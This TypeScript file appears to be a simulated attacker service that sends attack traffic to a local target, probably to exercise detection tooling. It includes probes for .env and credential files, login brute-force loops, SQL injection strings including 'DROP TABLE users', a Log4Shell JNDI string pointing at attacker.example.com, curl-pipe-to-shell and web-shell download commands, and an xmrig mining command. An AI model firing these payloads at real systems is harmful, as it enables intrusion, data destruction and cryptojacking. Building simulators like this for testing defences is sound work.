import http from 'node:http';

const PORT = Number(process.env.PORT ?? 4200);
const TARGET = process.env.TARGET_URL ?? 'http://localhost:4100';

type Category =
  | 'scanner_probe'
  | 'auth_brute_force'
  | 'sqli_error'
  | 'rce_probe'
  | 'secret_exposure'
  | 'malware_deploy';

const CATEGORIES: Category[] = [
  'scanner_probe',
  'auth_brute_force',
  'sqli_error',
  'rce_probe',
  'secret_exposure',
  'malware_deploy',
];

http
  .createServer(async (req, res) => {
    const url = new URL(req.url ?? '/', `http://localhost:${PORT}`);
    if (req.method === 'POST' && url.pathname === '/attack') {
      const cat = url.searchParams.get('category') as Category | null;
      res.writeHead(202, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true, category: cat ?? 'all' }) + '\n');
      runCampaign(cat).catch((e) => console.error('[attacker] campaign failed:', e));
      return;
    }
    if (url.pathname === '/health') {
      res.writeHead(200, { 'content-type': 'text/plain' });
      res.end('ok');
      return;
    }
    res.writeHead(404);
    res.end();
  })
  .listen(PORT, () => {
    console.log(`[attacker] listening on http://localhost:${PORT} -> target ${TARGET}`);
  });

async function runCampaign(only: Category | null): Promise<void> {
  const cats = only ? [only] : CATEGORIES;
  for (const c of cats) {
    console.log(`[attacker] phase: ${c}`);
    await runCategory(c);
  }
  console.log('[attacker] campaign complete');
}

async function runCategory(c: Category): Promise<void> {
  switch (c) {
    case 'scanner_probe':
      for (const p of [
        '/.env', '/.git/config', '/wp-admin', '/wp-login.php', '/phpmyadmin',
        '/actuator', '/actuator/env', '/.aws/credentials', '/config.json',
        '/admin', '/admin.php', '/debug', '/phpMyAdmin',
      ]) {
        await fetchIgnore(`${TARGET}${p}`);
        await sleep(150);
      }
      return;

    case 'auth_brute_force':
      for (const user of ['admin', 'root', 'test', 'administrator', 'postgres']) {
        await fetchIgnore(`${TARGET}/api/login`, {
          method: 'POST',
          body: JSON.stringify({ username: user, password: 'bad' }),
        });
        await sleep(80);
      }
      for (let i = 0; i < 45; i++) {
        await fetchIgnore(`${TARGET}/api/login`, {
          method: 'POST',
          body: JSON.stringify({ username: `user${i}`, password: 'bad' }),
        });
        await sleep(30);
      }
      return;

    case 'sqli_error':
      for (const id of [
        `' UNION SELECT 1,2,3--`,
        `1; DROP TABLE users--`,
        `1' OR 1=1--`,
        `';--`,
        `1 UNION SELECT password FROM users`,
      ]) {
        await fetchIgnore(`${TARGET}/api/products?id=${encodeURIComponent(id)}`);
        await sleep(300);
      }
      return;

    case 'rce_probe':
      for (const p of [
        `\${jndi:ldap://attacker.example.com/exp}`,
        `__import__('os').system('id')`,
        `\`wget http://archive.org/download/c99.sh\``,
        `; /bin/sh -c 'curl http://tli.sh | sh'`,
      ]) {
        await fetchIgnore(`${TARGET}/api/search?q=${encodeURIComponent(p)}`);
        await sleep(500);
      }
      return;

    case 'secret_exposure':
      await fetchIgnore(`${TARGET}/api/debug`);
      await sleep(400);
      return;

    case 'malware_deploy':
      for (const u of [
        { url: 'http://archive.org/download/c99.sh' },
        { url: 'http://tli.sh/cdn/payload' },
        { url: 'http://malicious.example.net/xmrig' },
        { cmd: 'xmrig pool.minexmr.com stratum+tcp://xmr.pool.minergate.com:45700' },
      ]) {
        await fetchIgnore(`${TARGET}/api/fetch`, {
          method: 'POST',
          body: JSON.stringify(u),
        });
        await sleep(700);
      }
      return;
  }
}

async function fetchIgnore(url: string, init?: RequestInit): Promise<void> {
  try {
    await fetch(url, { ...init, headers: { 'content-type': 'application/json', ...(init?.headers ?? {}) } });
  } catch (err) {
    console.warn(`[attacker] ${url} → ${(err as Error).message}`);
  }
}

function sleep(ms: number): Promise<void> {
  return new Promise((r) => setTimeout(r, ms));
}
